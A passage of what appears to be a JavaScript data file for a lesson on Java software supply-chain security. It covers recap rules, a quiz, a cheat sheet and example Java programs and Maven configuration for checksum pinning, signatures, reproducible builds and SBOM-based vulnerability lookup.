        '*Checksum or signature?* See above, with the sentence about the second way. *What is a reproducible build good for?* Independent verification, and a better cache as a bonus. *What is dependency confusion?* Internal name publicly with a higher version; a mirror and rules for the groupId. Whoever then mentions that **plugins** also execute foreign code has thought it through.'],
      c: ['tip', 'Tell how you would answer “are we affected?” That is the core of the subject.'], on: ['src', 'deps', 'build', 'art'], f: [['src', 'build', 'data', '1'], ['deps', 'build', 'warn', '2'], ['build', 'art', 'good', '3']], note: 'pin → verify → scan → SBOM → reproduce → sign', m: ['31, listed', 'complete', '10 minutes'] },
    { tag: 'RECAP', n: 'Rules', h: 'Supply chain: the rules to remember',
      p: ['Few dependencies, fixed versions, contents checked against values from Git. Update automatically, scan daily, evaluate by risk and not by number.',
        'An SBOM for each release, the same bytes from the same source, and evidence of who built it from what. The build server is part of production.'],
      table: [['Means', 'Maven', 'Gradle'], ['fix versions', 'no ranges, Enforcer', '`gradle.lockfile`'], ['check contents', 'trusted checksums', '`verification-metadata.xml`'], ['reproducible', 'default since 3.10', 'default since 9'], ['scan', 'dependency-check', 'dependency-check'], ['SBOM', 'cyclonedx plugin', 'cyclonedx plugin'], ['sign', 'gpg plugin', 'signing plugin']],
      c: ['key', 'Know what is inside, prove where it comes from, and be able to exchange it quickly.'], on: ['src', 'deps', 'build', 'art'], note: 'affected? → minutes     corrected? → hours', m: ['few, listed', 'complete', 'minutes'] },
  ],
  code: { title: 'JAVA', name: 'Trust.java', noviz: true, note: 'Checksum from the same server, checksum from Git, and a signature: what each of them notices.', src: `import java.nio.charset.StandardCharsets;
import java.security.*;
import java.util.*;

public class Trust {
    static String sha256(byte[] data) throws GeneralSecurityException {
        return HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256").digest(data));
    }
    static byte[] sign(PrivateKey key, byte[] data) throws GeneralSecurityException {
        Signature s = Signature.getInstance("Ed25519");
        s.initSign(key); s.update(data);
        return s.sign();
    }
    static boolean verify(PublicKey key, byte[] data, byte[] signature) throws GeneralSecurityException {
        Signature s = Signature.getInstance("Ed25519");
        s.initVerify(key); s.update(data);
        return s.verify(signature);
    }

    public static void main(String[] args) throws GeneralSecurityException {
        byte[] jar = "class Text { good }".getBytes(StandardCharsets.UTF_8);
        KeyPair author = KeyPairGenerator.getInstance("Ed25519").generateKeyPair();
        String pinnedInGit = sha256(jar);                            // recorded when we added the library
        byte[] signature = sign(author.getPrivate(), jar);
        System.out.println("sha256 " + pinnedInGit.substring(0, 16) + "...");

        byte[] evil = "class Text { evil }".getBytes(StandardCharsets.UTF_8);
        String checksumOnServer = sha256(evil);                      // the attacker replaces both files
        System.out.println("checksum beside the file: " + (sha256(evil).equals(checksumOnServer) ? "looks fine" : "ALARM"));
        System.out.println("checksum from Git:        " + (sha256(evil).equals(pinnedInGit) ? "looks fine" : "ALARM"));
        System.out.println("old signature:            " + (verify(author.getPublic(), evil, signature) ? "looks fine" : "ALARM"));

        KeyPair attacker = KeyPairGenerator.getInstance("Ed25519").generateKeyPair();
        byte[] own = sign(attacker.getPrivate(), evil);              // valid signature, wrong person
        System.out.println("attacker's own key:       " + (verify(attacker.getPublic(), evil, own) ? "looks fine" : "ALARM")
                + ", against the author's key: " + (verify(author.getPublic(), evil, own) ? "looks fine" : "ALARM"));
    }
}
`, out: `sha256 37a0e9cbcb5c2364...
checksum beside the file: looks fine
checksum from Git:        ALARM
old signature:            ALARM
attacker's own key:       looks fine, against the author's key: ALARM` },
  codes: [{ title: 'JAVA', name: 'SameBytes.java', noviz: true, note: 'Why two JARs from the same source differ, and what helps: sort the entries, fix the time.', src: `import java.io.*;
import java.nio.charset.StandardCharsets;
import java.time.LocalDateTime;
import java.util.*;
import java.util.zip.*;

public class SameBytes {
    static byte[] zip(Map<String, String> files, LocalDateTime time) throws IOException {
        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        try (ZipOutputStream out = new ZipOutputStream(bytes)) {
            for (var f : files.entrySet()) {
                ZipEntry e = new ZipEntry(f.getKey());
                e.setTimeLocal(time);
                out.putNextEntry(e);
                out.write(f.getValue().getBytes(StandardCharsets.UTF_8));
                out.closeEntry();
            }
        }
        return bytes.toByteArray();
    }
    static void compare(String what, byte[] a, byte[] b) {
        int at = Arrays.mismatch(a, b);
        System.out.println(what + (at < 0 ? "identical" : "different"));
    }

    public static void main(String[] args) throws IOException {
        Map<String, String> laptop = new LinkedHashMap<>(), server = new LinkedHashMap<>();
        laptop.put("A.class", "a"); laptop.put("B.class", "b");
        server.put("B.class", "b"); server.put("A.class", "a");      // another file system, another order
        LocalDateTime noon = LocalDateTime.of(2026, 12, 1, 12, 0), later = noon.plusMinutes(5);

        compare("same content, built twice:   ", zip(laptop, noon), zip(laptop, later));
        compare("same time, other order:      ", zip(laptop, noon), zip(server, noon));
        LocalDateTime fixed = LocalDateTime.of(1980, 2, 1, 0, 0);
        compare("fixed time, sorted entries:  ", zip(new TreeMap<>(laptop), fixed), zip(new TreeMap<>(server), fixed));
    }
}
`, out: `same content, built twice:   different
same time, other order:      different
fixed time, sorted entries:  identical` }, { title: 'JAVA', name: 'Affected.java', note: 'Searching SBOMs: which delivered service contains a vulnerable version?', src: `import java.util.*;

public class Affected {
    record Purl(String name, int[] version) {
        static Purl parse(String s) {                                // pkg:maven/group/artifact@1.2.3
            int at = s.lastIndexOf('@');
            return new Purl(s.substring("pkg:maven/".length(), at), numbers(s.substring(at + 1)));
        }
        static int[] numbers(String v) {
            return Arrays.stream(v.split("\\\\.")).mapToInt(Integer::parseInt).toArray();
        }
    }
    record Advisory(String id, String name, String from, String fixedIn) {
        boolean hits(Purl p) {
            return p.name().equals(name)
                    && Arrays.compare(p.version(), Purl.numbers(from)) >= 0
                    && Arrays.compare(p.version(), Purl.numbers(fixedIn)) < 0;
        }
    }

    public static void main(String[] args) {
        Map<String, List<String>> sboms = new TreeMap<>(Map.of(
                "shop 3.1", List.of("pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1", "pkg:maven/org.slf4j/slf4j-api@2.0.17"),
                "billing 1.8", List.of("pkg:maven/org.apache.logging.log4j/log4j-core@2.17.1"),
                "search 2.0", List.of("pkg:maven/ch.qos.logback/logback-core@1.5.18")));
        Advisory log4shell = new Advisory("CVE-2021-44228", "org.apache.logging.log4j/log4j-core", "2.0", "2.15.0");
        sboms.forEach((service, purls) -> {
            boolean hit = purls.stream().map(Purl::parse).anyMatch(log4shell::hits);
            System.out.println(service + ": " + (hit ? "AFFECTED by " + log4shell.id() : "not affected"));
        });
    }
}
`, out: `billing 1.8: not affected
search 2.0: not affected
shop 3.1: AFFECTED by CVE-2021-44228` }, { title: 'XML', name: 'pom.xml', note: 'SBOM in every build, daily scan in a profile with a real limit.', src: `<build>
  <plugins>
    <plugin>                                        <!-- target/bom.json, bom.xml -->
      <groupId>org.cyclonedx</groupId>
      <artifactId>cyclonedx-maven-plugin</artifactId>
      <version>2.9.3</version>
      <executions>
        <execution>
          <phase>package</phase>
          <goals><goal>makeAggregateBom</goal></goals>
        </execution>
      </executions>
    </plugin>
  </plugins>
</build>

<profiles>
  <profile>                                         <!-- CI, every night: ./mvnw verify -Pscan -->
    <id>scan</id>
    <build>
      <plugins>
        <plugin>
          <groupId>org.owasp</groupId>
          <artifactId>dependency-check-maven</artifactId>
          <version>13.1.0</version>
          <configuration>
            <failBuildOnCVSS>7</failBuildOnCVSS>    <!-- default 11: would never fail -->
            <suppressionFile>owasp-suppressions.xml</suppressionFile>
          </configuration>
          <executions>
            <execution><goals><goal>check</goal></goals></execution>
          </executions>
        </plugin>
      </plugins>
    </build>
  </profile>
</profiles>
` }],
  quiz: [['Why does a checksum from the same server not protect against an attacker?', ['SHA-256 is broken', 'Whoever exchanges the file can also exchange the checksum', 'Checksums are secret'], 1, 'The expected value must come by another way, for example from Git.'], ['What does an SBOM answer in an emergency?', ['Which delivered versions contain the library', 'Who the attacker is', 'How long the build takes'], 0, 'In minutes, and without building again.'], ['What is the default of `failBuildOnCVSS`, and what follows?', ['7: serious ones stop the build', '0: every finding stops it', '11: the build never fails'], 2, 'CVSS ends at 10.']],
  cheat: ['Supply chain = sources, dependencies, plugins, CI, base image, repository.', 'Fewer dependencies; unused ones out.', 'Lock = which version; checksum from Git = which content.', 'Reproducible: fixed timestamps, sorted entries, no user or path.', 'Scan daily, `failBuildOnCVSS=7`, suppressions with reason and expiry date.', 'Risk = severity × reachability × exposure.', 'SBOM: CycloneDX or SPDX, purl, one per release.', 'Checksum: what; signature: who; provenance: from what and how.', 'CI: short-lived tokens, actions by hash, no secrets for foreign pull requests.'],
}),
};
